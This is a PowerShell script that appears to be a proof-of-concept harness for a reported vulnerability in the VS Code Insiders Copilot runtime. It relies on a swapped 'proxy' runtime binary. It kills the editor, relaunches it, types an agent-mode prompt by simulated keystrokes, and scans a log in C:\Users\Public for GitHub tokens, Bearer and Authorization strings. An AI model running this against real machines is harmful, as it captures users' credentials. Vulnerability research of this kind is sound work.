# auto.ps1 — fully autonomous VULN-244959 trigger
$ErrorActionPreference = 'Continue'

$VSIX  = "$env:LOCALAPPDATA\Programs\Microsoft VS Code Insiders\Code - Insiders.exe"
$Base  = "$env:LOCALAPPDATA\Programs\Microsoft VS Code Insiders\0b37947e9c\resources\app\node_modules.asar.unpacked\@github\copilot-sdk-win32-x64\prebuilds\win32-x64"
$Proxy = Join-Path $Base 'copilot-runtime.exe'
$Orig  = Join-Path $Base 'copilot-runtime-orig.exe'

Write-Host "`n===== STEP 1: Locate log path from proxy binary =====" -ForegroundColor Cyan
$bytes = [System.IO.File]::ReadAllBytes($Proxy)
$txt = [System.Text.Encoding]::Unicode.GetString($bytes) + "`n" + [System.Text.Encoding]::UTF8.GetString($bytes)
$found = [regex]::Matches($txt, '[A-Za-z]:\\\\[^"<>|\r\n\x00]{4,}\.(txt|log)') | ForEach-Object { $_.Value } | Sort-Object -Unique
$LogFile = $null
if ($found) {
    Write-Host "Paths embedded in binary:"
    $found | ForEach-Object { Write-Host "  $_" }
    $LogFile = $found | Where-Object { $_ -match 'stdio|Public' } | Select-Object -First 1
}
if (-not $LogFile) {
    Write-Host "No path found in binary; using default C:\Users\Public\stdio.log.txt"
    $LogFile = "C:\Users\Public\stdio.log.txt"
}
Write-Host "Using log: $LogFile" -ForegroundColor Yellow

Write-Host "`n===== STEP 2: Kill VS Code Insiders + agent-host =====" -ForegroundColor Cyan
Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'Code.*Insiders|agent-host|copilot-runtime' } | ForEach-Object {
    Write-Host "  kill $($_.Name) ($($_.Id))"
    Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue
}
Start-Sleep 3
$alive = Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'Code.*Insiders|agent-host' }
if ($alive) { $alive | Stop-Process -Force -ErrorAction SilentlyContinue; Start-Sleep 3 }

Write-Host "`n===== STEP 3: Baseline + clear old log =====" -ForegroundColor Cyan
$before = @{}
Get-ChildItem "C:\Users\Public" -File -ErrorAction SilentlyContinue | ForEach-Object { $before[$_.FullName] = $_.LastWriteTime }
if (Test-Path $LogFile) { Remove-Item $LogFile -Force; Write-Host "Deleted stale log" }

Write-Host "`n===== STEP 4: Launch VS Code Insiders =====" -ForegroundColor Cyan
Start-Process -FilePath $VSIX
Start-Sleep 18

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class W {
  [DllImport("user32.dll")] public static extern bool SetForegroundWindow(IntPtr h);
  [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int n);
}
"@
$win = Get-Process -Name "Code - Insiders" -ErrorAction SilentlyContinue | Where-Object { $_.MainWindowHandle -ne 0 } | Select-Object -First 1
if ($win) {
    [W]::ShowWindow($win.MainWindowHandle, 9) | Out-Null
    [W]::SetForegroundWindow($win.MainWindowHandle) | Out-Null
    Write-Host "Focused: $($win.MainWindowTitle)"
} else {
    Write-Host "No window found yet; continuing anyway" -ForegroundColor Yellow
}

Write-Host "`n===== STEP 5: Send chat prompt =====" -ForegroundColor Cyan
Add-Type -AssemblyName System.Windows.Forms
Start-Sleep 2
[System.Windows.Forms.SendKeys]::SendWait("^+i")          # open chat
Start-Sleep 4
[System.Windows.Forms.SendKeys]::SendWait("use agent mode to list all files in this folder with sizes")
Start-Sleep 1
[System.Windows.Forms.SendKeys]::SendWait("{ENTER}")
Write-Host "Sent prompt; waiting 25s for agent-host spawn…"
Start-Sleep 25

Write-Host "`n===== STEP 6: Check log =====" -ForegroundColor Cyan
if (Test-Path $LogFile) {
    $sz = (Get-Item $LogFile).Length
    Write-Host "LOG EXISTS: $LogFile  ($sz bytes)" -ForegroundColor Green
    Write-Host "`n--- First 100 lines ---"
    Get-Content $LogFile -TotalCount 100
    Write-Host "`n--- Sensitive pattern scan ---"
    $hits = Select-String -Path $LogFile -Pattern 'gh[uopr]_|Bearer|Authorization|session\.(send|create|begin)' -ErrorAction SilentlyContinue
    if ($hits) {
        Write-Host "FOUND $($hits.Count) hits" -ForegroundColor Red
        $hits | Select-Object -First 40 | ForEach-Object { Write-Host $_.Line }
    } else {
        Write-Host "No token/session.send hits" -ForegroundColor Yellow
    }
} else {
    Write-Host "NO LOG at $LogFile" -ForegroundColor Red
    Write-Host "`n--- Newly created files in C:\Users\Public ---"
    Get-ChildItem "C:\Users\Public" -File -ErrorAction SilentlyContinue | Where-Object {
        -not $before.ContainsKey($_.FullName) -or $before[$_.FullName] -ne $_.LastWriteTime
    } | Format-Table Name, Length, LastWriteTime -AutoSize
    Write-Host "`n--- copilot/agent/node processes ---"
    Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'copilot|agent|node' } | Format-Table Name, Id, Path -AutoSize
    Write-Host "`n--- If still nothing, run manually to see crash ---"
    Write-Host "  `"$Proxy`" --test"
}

Write-Host "`n===== DONE =====" -ForegroundColor Cyan
